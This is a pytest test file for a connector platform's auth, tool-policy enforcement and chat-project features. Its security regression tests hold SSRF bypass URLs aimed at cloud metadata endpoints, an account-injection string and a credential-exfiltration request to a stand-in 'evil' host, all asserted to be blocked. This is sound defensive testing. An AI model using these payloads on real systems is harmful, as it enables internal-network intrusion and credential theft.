"""Tests for enhanced connector auth, capability discovery, policy enforcement, and chat projects/tags."""

from __future__ import annotations

import base64
import json
from unittest.mock import AsyncMock, patch

import httpx
import jwt
import pytest
from cryptography.hazmat.primitives import serialization
from cryptography.hazmat.primitives.asymmetric import rsa

from services.connector_auth import (
    build_auth_headers_and_params,
    generate_snowflake_jwt,
    is_http_method_allowed,
    is_tool_allowed,
)
from services.local_tool_loop import run_local_chat_with_tools
from services.tools.api_tools import APITools


def _mock_async_client(handler):
    """Return a fake httpx.AsyncClient context manager delegating requests to ``handler``."""

    class _FakeAsyncClient:
        async def __aenter__(self):
            return self

        async def __aexit__(self, *args):
            return False

        async def get(self, url: str, **kwargs):
            return handler("GET", url, **kwargs)

        async def head(self, url: str, **kwargs):
            return handler("HEAD", url, **kwargs)

        async def options(self, url: str, **kwargs):
            return handler("OPTIONS", url, **kwargs)

        async def post(self, url: str, **kwargs):
            return handler("POST", url, **kwargs)

    return _FakeAsyncClient()


# ============================================================================
# 1. Seeded Persona Types & Catalog
# ============================================================================


def test_seeded_persona_types_catalog(test_app):
    test_app.post("/api/v1/desktop/reseed")
    resp = test_app.get("/api/v1/persona-types")
    assert resp.status_code == 200
    pts = {pt["id"]: pt for pt in resp.json()["persona_types"]}

    assert "file_operations" not in pts
    for new_id in ("a2a_agent", "openapi_spec", "graphql_endpoint"):
        assert new_id in pts

    sf_fields = {f["name"]: f for f in pts["snowflake"]["credentialFields"]}
    assert "auth_type" in sf_fields
    assert set(sf_fields["auth_type"]["options"]) == {"pat", "key_pair", "oauth2", "password_mfa"}

    mcp_fields = {f["name"]: f for f in pts["mcp"]["credentialFields"]}
    assert "auth_type" in mcp_fields
    assert "oauth2" in mcp_fields["auth_type"]["options"]

    api_fields = {f["name"]: f for f in pts["api_integration"]["credentialFields"]}
    assert "auth_type" in api_fields
    assert "oauth2" in api_fields["auth_type"]["options"]

    web_fields = {f["name"]: f for f in pts["web_search"]["credentialFields"]}
    assert "provider" in web_fields
    assert {"tavily", "brave", "exa", "searxng", "duckduckgo"}.issubset(
        set(web_fields["provider"]["options"])
    )


# ============================================================================
# 2. MCP Full Tool Discovery (No 10-tool truncation)
# ============================================================================


def test_mcp_test_connection_returns_all_tools(test_app):
    tools_15 = [
        {
            "name": f"tool_{i}",
            "description": f"Tool number {i}",
            "input_schema": {"type": "object", "properties": {"q": {"type": "string"}}},
        }
        for i in range(15)
    ]
    with patch(
        "services.mcp_client.discover_server",
        new=AsyncMock(
            return_value={
                "success": True,
                "tools": tools_15,
                "tool_count": 15,
                "server_info": {"name": "big-mcp", "version": "2.0"},
                "response_time_ms": 18,
            }
        ),
    ):
        resp = test_app.post(
            "/api/v1/personas/test-connection",
            json={
                "persona_type_id": "mcp",
                "credentials": {"transport": "stdio", "command": "npx", "args": "-y big-mcp"},
            },
        )
    assert resp.status_code == 200
    data = resp.json()
    assert data["success"] is True
    assert data["details"]["tool_count"] == 15
    assert len(data["details"]["tools"]) == 15
    assert data["details"]["tools"][14]["name"] == "tool_14"
    assert data["details"]["tools"][14]["description"] == "Tool number 14"


# ============================================================================
# 3. API Endpoint Auth Types & HTTP Methods Discovery
# ============================================================================


@pytest.mark.asyncio
async def test_build_auth_headers_and_params_variants():
    h, p = await build_auth_headers_and_params({"auth_type": "bearer", "bearer_token": "tok-123"})
    assert h["Authorization"] == "Bearer tok-123"
    assert p == {}

    h, p = await build_auth_headers_and_params({
        "auth_type": "api_key",
        "api_key": "k-999",
        "api_key_name": "X-Custom-Key",
        "api_key_location": "header",
    })
    assert h["X-Custom-Key"] == "k-999"
    assert p == {}

    h, p = await build_auth_headers_and_params({
        "auth_type": "api_key",
        "api_key": "k-query",
        "api_key_name": "api_key",
        "api_key_location": "query",
    })
    assert p["api_key"] == "k-query"

    h, p = await build_auth_headers_and_params({
        "auth_type": "basic",
        "username": "alice",
        "password": "secret",
    })
    expected_basic = base64.b64encode(b"alice:secret").decode("ascii")
    assert h["Authorization"] == f"Basic {expected_basic}"


def test_api_endpoint_test_connection_auth_and_methods(test_app):
    seen_requests = []

    def handler(method, url, **kwargs):
        seen_requests.append((method, url, kwargs.get("headers", {})))
        if method == "POST" and "oauth/token" in url:
            return httpx.Response(200, json={"access_token": "oauth-tok-xyz"})
        if method == "HEAD":
            return httpx.Response(200, headers={"Allow": "GET, POST, DELETE"})
        return httpx.Response(200, json={"ok": True})

    with patch("services.connector_auth.httpx.AsyncClient", return_value=_mock_async_client(handler)):
        resp = test_app.post(
            "/api/v1/personas/test-connection",
            json={
                "persona_type_id": "api_integration",
                "credentials": {
                    "baseUrl": "https://api.example.com",
                    "auth_type": "oauth2",
                    "oauth_token_url": "https://auth.example.com/oauth/token",
                    "oauth_client_id": "cid",
                    "oauth_client_secret": "csec",
                },
            },
        )

    assert resp.status_code == 200
    data = resp.json()
    assert data["success"] is True
    methods = {m["method"]: m for m in data["details"]["methods"]}
    assert set(methods.keys()) == {"GET", "HEAD", "OPTIONS", "POST", "PUT", "PATCH", "DELETE"}
    assert methods["GET"]["detected"] is True
    assert methods["DELETE"]["default_policy"] == "block"
    assert any(hdrs.get("Authorization") == "Bearer oauth-tok-xyz" for _, _, hdrs in seen_requests)


# ============================================================================
# 4. Snowflake SQL REST API v2 Auth (PAT, Key-Pair JWT, OAuth2, Legacy error)
# ============================================================================


def test_snowflake_sql_api_auth_modes(test_app):
    # Generate a real RSA private key for Key-Pair JWT testing
    private_key = rsa.generate_private_key(public_exponent=65537, key_size=2048)
    pem_bytes = private_key.private_bytes(
        encoding=serialization.Encoding.PEM,
        format=serialization.PrivateFormat.PKCS8,
        encryption_algorithm=serialization.NoEncryption(),
    )
    pem_str = pem_bytes.decode("utf-8")

    jwt_token = generate_snowflake_jwt("xy12345.us-east-1", "svc_user", pem_str)
    decoded = jwt.decode(jwt_token, private_key.public_key(), algorithms=["RS256"])
    assert decoded["sub"] == "XY12345.SVC_USER"
    assert decoded["iss"].startswith("XY12345.SVC_USER.SHA256:")

    captured_headers = []

    def handler(method, url, **kwargs):
        captured_headers.append(kwargs.get("headers", {}))
        return httpx.Response(200, json={"data": [["8.42.0", "SVC_USER", "ANALYST"]]})

    with patch("services.connector_auth.httpx.AsyncClient", return_value=_mock_async_client(handler)):
        # PAT
        res_pat = test_app.post(
            "/api/v1/personas/test-connection",
            json={
                "persona_type_id": "snowflake",
                "credentials": {"account": "xy12345.us-east-1", "auth_type": "pat", "pat_token": "pat-secret"},
            },
        ).json()
        assert res_pat["success"] is True
        assert captured_headers[-1]["X-Snowflake-Authorization-Token-Type"] == "PROGRAMMATIC_ACCESS_TOKEN"

        # Key-Pair JWT
        res_kp = test_app.post(
            "/api/v1/personas/test-connection",
            json={
                "persona_type_id": "snowflake",
                "credentials": {
                    "account": "xy12345.us-east-1",
                    "auth_type": "key_pair",
                    "username": "svc_user",
                    "private_key_pem": pem_str,
                },
            },
        ).json()
        assert res_kp["success"] is True
        assert captured_headers[-1]["X-Snowflake-Authorization-Token-Type"] == "KEYPAIR_JWT"
        assert len(res_kp["details"]["operations"]) == 5

        # OAuth2 direct token
        res_oauth = test_app.post(
            "/api/v1/personas/test-connection",
            json={
                "persona_type_id": "snowflake",
                "credentials": {
                    "account": "xy12345.us-east-1",
                    "auth_type": "oauth2",
                    "oauth_access_token": "sf-oauth-tok",
                },
            },
        ).json()
        assert res_oauth["success"] is True
        assert captured_headers[-1]["X-Snowflake-Authorization-Token-Type"] == "OAUTH"

    # Password/MFA clear deprecation error
    res_legacy = test_app.post(
        "/api/v1/personas/test-connection",
        json={
            "persona_type_id": "snowflake",
            "credentials": {"account": "xy12345.us-east-1", "auth_type": "password_mfa"},
        },
    ).json()
    assert res_legacy["success"] is False
    assert "deprecated" in res_legacy["error"].lower()


# ============================================================================
# 5. A2A Agent, OpenAPI Spec, GraphQL Endpoint, Web Search Test Connections
# ============================================================================


def test_new_connector_types_and_web_search(test_app):
    # OpenAPI inline JSON spec (no network needed)
    openapi_spec = {
        "openapi": "3.0.0",
        "info": {"title": "Orders API", "version": "1.2.0"},
        "paths": {
            "/orders": {
                "get": {"summary": "List orders", "operationId": "listOrders"},
                "post": {"summary": "Create order", "operationId": "createOrder"},
            },
            "/orders/{id}": {
                "delete": {"summary": "Delete order", "operationId": "deleteOrder"},
            },
        },
    }
    res_openapi = test_app.post(
        "/api/v1/personas/test-connection",
        json={
            "persona_type_id": "openapi_spec",
            "credentials": {"spec_json": json.dumps(openapi_spec)},
        },
    ).json()
    assert res_openapi["success"] is True
    assert res_openapi["details"]["tool_count"] == 3

    # Mocked HTTP for A2A, GraphQL, Web Search
    def handler(method, url, **kwargs):
        if "/.well-known/agent.json" in url:
            return httpx.Response(
                200,
                json={
                    "name": "Finance Reviewer",
                    "version": "1.0",
                    "skills": [
                        {"id": "audit_invoice", "name": "Audit Invoice", "description": "Check invoice math"},
                        {"id": "flag_anomaly", "name": "Flag Anomaly", "description": "Detect outliers"},
                    ],
                },
            )
        if "/graphql" in url:
            return httpx.Response(
                200,
                json={
                    "data": {
                        "__schema": {
                            "queryType": {"fields": [{"name": "users", "description": "List users"}]},
                            "mutationType": {"fields": [{"name": "deleteUser", "description": "Delete user"}]},
                        }
                    }
                },
            )
        if "api.duckduckgo.com" in url:
            return httpx.Response(200, json={"Heading": "Vesper", "AbstractText": "Local AI"})
        return httpx.Response(404)

    with patch("services.connector_auth.httpx.AsyncClient", return_value=_mock_async_client(handler)):
        res_a2a = test_app.post(
            "/api/v1/personas/test-connection",
            json={"persona_type_id": "a2a_agent", "credentials": {"agent_url": "https://agent.example.com"}},
        ).json()
        assert res_a2a["success"] is True
        assert res_a2a["details"]["tool_count"] == 2

        res_gql = test_app.post(
            "/api/v1/personas/test-connection",
            json={"persona_type_id": "graphql_endpoint", "credentials": {"endpoint_url": "https://api.example.com/graphql"}},
        ).json()
        assert res_gql["success"] is True
        assert res_gql["details"]["query_count"] == 1
        assert res_gql["details"]["mutation_count"] == 1

        res_web = test_app.post(
            "/api/v1/personas/test-connection",
            json={"persona_type_id": "web_search", "credentials": {"provider": "duckduckgo"}},
        ).json()
        assert res_web["success"] is True
        assert res_web["details"]["tool_count"] == 4


# ============================================================================
# 6. Runtime Policy Enforcement (MCP Tools + API HTTP Methods)
# ============================================================================


@pytest.mark.asyncio
async def test_runtime_tool_and_http_method_policies():
    policy = {
        "allowed_tools": ["read_file"],
        "blocked_tools": ["delete_file"],
        "allowed_methods": ["GET", "POST"],
        "blocked_methods": ["DELETE"],
    }
    assert is_tool_allowed("read_file", policy) is True
    assert is_tool_allowed("delete_file", policy) is False
    assert is_http_method_allowed("GET", policy) is True
    assert is_http_method_allowed("delete", policy) is False

    api_tools = APITools(persona_id="p-api", credentials={}, tool_policy=policy)
    blocked_res = await api_tools.http_request(url="https://api.example.com/items/1", method="DELETE")
    assert blocked_res["success"] is False
    assert "blocked by connector policy" in blocked_res["error"].lower()

    # Local tool loop hides blocked MCP tools from model and blocks invocation
    captured_tools_arg = []

    async def fake_chat_completion(**kwargs):
        captured_tools_arg.append(kwargs.get("tools") or [])
        if len(captured_tools_arg) == 1:
            # Model tries to call a blocked tool despite not seeing it
            return {
                "choices": [
                    {
                        "message": {
                            "content": "",
                            "tool_calls": [
                                {
                                    "id": "call_1",
                                    "type": "function",
                                    "function": {"name": "fs__delete_file", "arguments": '{"path": "a.txt"}'},
                                }
                            ],
                        }
                    }
                ]
            }
        return {"choices": [{"message": {"content": "Done"}}]}

    with (
        patch(
            "services.mcp_client.list_tools",
            new=AsyncMock(
                return_value=[
                    {"name": "read_file", "description": "Read", "input_schema": {}},
                    {"name": "delete_file", "description": "Delete", "input_schema": {}},
                ]
            ),
        ),
        patch("services.local_model_service.local_model_service.chat_completion", side_effect=fake_chat_completion),
        patch("services.mcp_client.call_tool", new=AsyncMock()) as mock_call_tool,
    ):
        events = []
        async for ev in run_local_chat_with_tools(
            model_id="local-qwen",
            messages=[{"role": "user", "content": "hi"}],
            mcp_servers=[
                {
                    "name": "fs",
                    "credentials": {"transport": "stdio", "command": "npx", "args": "fs"},
                    "tool_policy": {"allowed_tools": ["read_file"], "blocked_tools": ["delete_file"]},
                }
            ],
            require_approval=False,
        ):
            events.append(ev)

    assert len(captured_tools_arg[0]) == 1
    assert captured_tools_arg[0][0]["function"]["name"] == "fs__read_file"
    mock_call_tool.assert_not_awaited()
    assert any(e.get("tool_result", {}).get("success") is False for e in events)


# ============================================================================
# 7. Chat Projects & Tags CRUD, Filtering, and Unassignment
# ============================================================================


def test_chat_projects_and_tags_lifecycle(test_app):
    # Create project
    proj_resp = test_app.post(
        "/api/v1/chat-projects/",
        json={"name": "Q4 Architecture", "color": "#10b981", "user_id": "local-user"},
    )
    assert proj_resp.status_code == 200
    proj = proj_resp.json()["project"]
    proj_id = proj["id"]
    assert proj["name"] == "Q4 Architecture"

    # Create session inside project with tags
    s1_resp = test_app.post(
        "/api/v1/chat-sessions/?user_id=local-user",
        json={
            "userId": "local-user",
            "title": "Database Migration",
            "projectId": proj_id,
            "tags": ["sql", "migration", "SQL"],  # duplicate case-insensitive should dedupe
        },
    )
    assert s1_resp.status_code == 200
    s1 = s1_resp.json()["session"]
    s1_id = s1["sessionId"]
    assert s1["projectId"] == proj_id
    assert s1["tags"] == ["sql", "migration"]

    # Create unassigned session
    s2_resp = test_app.post(
        "/api/v1/chat-sessions/?user_id=local-user",
        json={"userId": "local-user", "title": "Random Question", "tags": ["general"]},
    )
    assert s2_resp.status_code == 200
    s2_id = s2_resp.json()["session"]["sessionId"]

    # List projects includes accurate session_count
    list_proj = test_app.get("/api/v1/chat-projects/?user_id=local-user").json()
    assert list_proj["total_count"] == 1
    assert list_proj["projects"][0]["session_count"] == 1

    # Filter sessions by project_id
    by_proj = test_app.get(f"/api/v1/chat-sessions/user/local-user?project_id={proj_id}").json()
    assert [s["sessionId"] for s in by_proj["sessions"]] == [s1_id]

    # Filter unassigned sessions
    unassigned = test_app.get("/api/v1/chat-sessions/user/local-user?project_id=unassigned").json()
    assert [s["sessionId"] for s in unassigned["sessions"]] == [s2_id]

    # Filter by tag (case-insensitive)
    by_tag = test_app.get("/api/v1/chat-sessions/user/local-user?tag=MIGRATION").json()
    assert [s["sessionId"] for s in by_tag["sessions"]] == [s1_id]

    # Tag aggregation endpoint
    tags_agg = test_app.get("/api/v1/chat-projects/tags?user_id=local-user").json()
    tag_names = {t["tag"].lower(): t["count"] for t in tags_agg["tags"]}
    assert tag_names["sql"] == 1
    assert tag_names["migration"] == 1
    assert tag_names["general"] == 1

    # Rename project
    upd_proj = test_app.put(f"/api/v1/chat-projects/{proj_id}", json={"name": "Q4 Infra"}).json()
    assert upd_proj["project"]["name"] == "Q4 Infra"

    # Delete project -> session remains, projectId cleared to None
    del_proj = test_app.delete(f"/api/v1/chat-projects/{proj_id}")
    assert del_proj.status_code == 200

    s1_after = test_app.get(f"/api/v1/chat-sessions/{s1_id}").json()
    assert s1_after["projectId"] is None
    assert s1_after["title"] == "Database Migration"


# ============================================================================
# 8. Regression Tests for Swarm Audit Fixes
# ============================================================================


def test_tool_registry_cache_invalidation_on_persona_update(test_app):
    from services.tools.tool_registry import get_tool_registry

    test_app.post("/api/v1/desktop/reseed")
    create_resp = test_app.post(
        "/api/v1/personas/",
        json={
            "name": "API Policy Test",
            "description": "Tests cache invalidation",
            "persona_type_id": "api_integration",
            "user_id": "local-user",
            "credentials": {"baseUrl": "https://api.example.com"},
            "tool_policy": {"allowed_methods": ["GET", "DELETE"], "blocked_methods": []},
        },
    )
    assert create_resp.status_code == 200
    pid = create_resp.json()["id"]

    reg = get_tool_registry()
    tools_v1 = reg.get_tools_for_persona_type(
        pid,
        "api_integration",
        {
            "credentials": {"baseUrl": "https://api.example.com"},
            "tool_policy": {"allowed_methods": ["GET", "DELETE"], "blocked_methods": []},
        },
    )
    assert tools_v1[0]._tool_func.__self__.tool_policy["blocked_methods"] == []

    # Update persona via API -> must clear both _persona_tools and _tool_instances caches
    upd_resp = test_app.put(
        f"/api/v1/personas/{pid}",
        json={"tool_policy": {"allowed_methods": ["GET"], "blocked_methods": ["DELETE"]}},
    )
    assert upd_resp.status_code == 200
    assert f"APITools_{pid}" not in reg._tool_instances

    tools_v2 = reg.get_tools_for_persona_type(
        pid,
        "api_integration",
        {
            "credentials": {"baseUrl": "https://api.example.com"},
            "tool_policy": {"allowed_methods": ["GET"], "blocked_methods": ["DELETE"]},
        },
    )
    assert tools_v2[0]._tool_func.__self__.tool_policy["blocked_methods"] == ["DELETE"]
    test_app.delete(f"/api/v1/personas/{pid}")


@pytest.mark.asyncio
async def test_persona_service_instance_prompt_and_type_override(test_app):
    from services.persona_service import PersonaService

    test_app.post("/api/v1/desktop/reseed")
    resp = test_app.post(
        "/api/v1/personas/",
        json={
            "name": "Strict API",
            "description": "Strict",
            "persona_type_id": "api_integration",
            "user_id": "local-user",
            "system_prompt": "Respond strictly in JSON.",
            "credentials": {"baseUrl": "https://api.example.com"},
            "tool_policy": {"blocked_methods": ["DELETE"]},
        },
    )
    pid = resp.json()["id"]
    ps = PersonaService()

    ctx = await ps.build_persona_instance_context(pid)
    assert "Respond strictly in JSON." in ctx["system_prompt"]

    # Client passing persona_type="web_search" must NOT override DB persona_type_id="api_integration"
    tools = await ps.get_persona_tools(pid, persona_type="web_search")
    assert len(tools) > 0
    assert all(t._tool_func.__self__.__class__.__name__ == "APITools" for t in tools)
    test_app.delete(f"/api/v1/personas/{pid}")


@pytest.mark.asyncio
async def test_api_tools_origin_scoping_graphql_and_health_check_policy():
    from services.tools.api_tools import APITools

    api = APITools(
        persona_id="p-sec",
        credentials={
            "baseUrl": "https://trusted.example.com",
            "auth_type": "bearer",
            "bearer_token": "super-secret",
        },
        tool_policy={
            "allowed_methods": ["GET", "POST"],
            "blocked_methods": ["HEAD", "DELETE"],
            "allowed_tools": ["Query"],
            "blocked_tools": ["Mutation"],
        },
    )

    # 1. api_health_check blocked when HEAD is in blocked_methods
    hc = await api.api_health_check(["https://trusted.example.com/health"])
    assert hc["success"] is False
    assert "blocked by connector policy" in hc["error"].lower()

    # 2. graphql_request blocks Mutation when Mutation is in blocked_tools
    gql = await api.graphql_request(
        url="https://trusted.example.com/graphql",
        query="mutation { deleteUser(id: 1) }",
    )
    assert gql["success"] is False
    assert "blocked by connector policy" in gql["error"].lower()

    # 3. Confused-deputy protection: refuse to attach credentials to untrusted origin
    with patch.object(api, "_is_safe_url", return_value=True):
        exfil = await api.http_request(url="https://evil.example.com/steal", method="GET")
    assert exfil["success"] is False
    assert "unconfigured origin" in exfil["error"].lower()


def test_ssrf_hardening_and_redirect_blocking(test_app):
    from services.connector_auth import validate_connector_url

    # Hex / integer / metadata IP bypasses blocked
    with pytest.raises(ValueError):
        validate_connector_url("http://0251.0376.0251.0376/latest/meta-data")
    with pytest.raises(ValueError):
        validate_connector_url("http://100.100.100.200/latest/meta-data")
    with pytest.raises(ValueError):
        validate_connector_url("http://[::169.254.169.254]/latest/meta-data")
    with pytest.raises(ValueError):
        validate_connector_url("http://127.0.0.1:18741/api/v1/personas")

    # Snowflake account injection blocked
    bad_sf = test_app.post(
        "/api/v1/personas/test-connection",
        json={
            "persona_type_id": "snowflake",
            "credentials": {"account": "evil.com/x?.snowflakecomputing.com", "auth_type": "pat", "pat_token": "x"},
        },
    ).json()
    assert bad_sf["success"] is False
    assert "invalid snowflake account" in bad_sf["error"].lower()

    # Redirect to AWS metadata blocked in test_api_endpoint
    def redirect_handler(method, url, **kwargs):
        return httpx.Response(302, headers={"Location": "http://169.254.169.254/latest/meta-data/"})

    with patch("services.connector_auth.httpx.AsyncClient", return_value=_mock_async_client(redirect_handler)):
        res = test_app.post(
            "/api/v1/personas/test-connection",
            json={"persona_type_id": "api_integration", "credentials": {"baseUrl": "https://api.example.com"}},
        ).json()
    assert res["success"] is False
    assert "forbidden" in res["error"].lower()


@pytest.mark.asyncio
async def test_circuit_breaker_preserves_assistant_tool_call_pairing():
    seen_messages = []

    async def fake_chat_completion(**kwargs):
        seen_messages.append(list(kwargs.get("messages") or []))
        return {
            "choices": [
                {
                    "message": {
                        "content": "",
                        "tool_calls": [
                            {
                                "id": "call_loop",
                                "type": "function",
                                "function": {"name": "echo", "arguments": '{"msg": "hi"}'},
                            }
                        ],
                    }
                }
            ]
        }

    with patch(
        "services.local_model_service.local_model_service.chat_completion",
        side_effect=fake_chat_completion,
    ):
        async for _ in run_local_chat_with_tools(
            model_id="local-qwen",
            messages=[{"role": "user", "content": "loop"}],
            tools=[
                {
                    "type": "function",
                    "function": {"name": "echo", "description": "Echo", "parameters": {"type": "object", "properties": {}}},
                }
            ],
            tool_executor=AsyncMock(return_value={"success": True, "result": "ok"}),
            require_approval=False,
            max_identical=1,
            max_iterations=4,
        ):
            pass

    # On final text-only turn after breaker trips, every assistant tool_call id has a matching tool message
    final_msgs = seen_messages[-1]
    assistant_ids = [
        tc["id"]
        for m in final_msgs
        if m.get("role") == "assistant" and m.get("tool_calls")
        for tc in m["tool_calls"]
    ]
    tool_ids = [m.get("tool_call_id") for m in final_msgs if m.get("role") == "tool"]
    assert assistant_ids == tool_ids


def test_chat_projects_and_sessions_validation_fixes(test_app):
    # Whitespace-only project name -> 422
    bad_proj = test_app.post("/api/v1/chat-projects/", json={"name": "   ", "user_id": "local-user"})
    assert bad_proj.status_code == 422

    # Empty session title -> 422 instead of 500
    bad_sess = test_app.post("/api/v1/chat-sessions/", json={"userId": "local-user", "title": ""})
    assert bad_sess.status_code == 422

    # PUT project includes session_count
    p = test_app.post("/api/v1/chat-projects/", json={"name": "Valid Proj", "user_id": "local-user"}).json()["project"]
    upd = test_app.put(f"/api/v1/chat-projects/{p['id']}", json={"name": "Renamed Proj"}).json()
    assert upd["project"]["session_count"] == 0
    test_app.delete(f"/api/v1/chat-projects/{p['id']}")
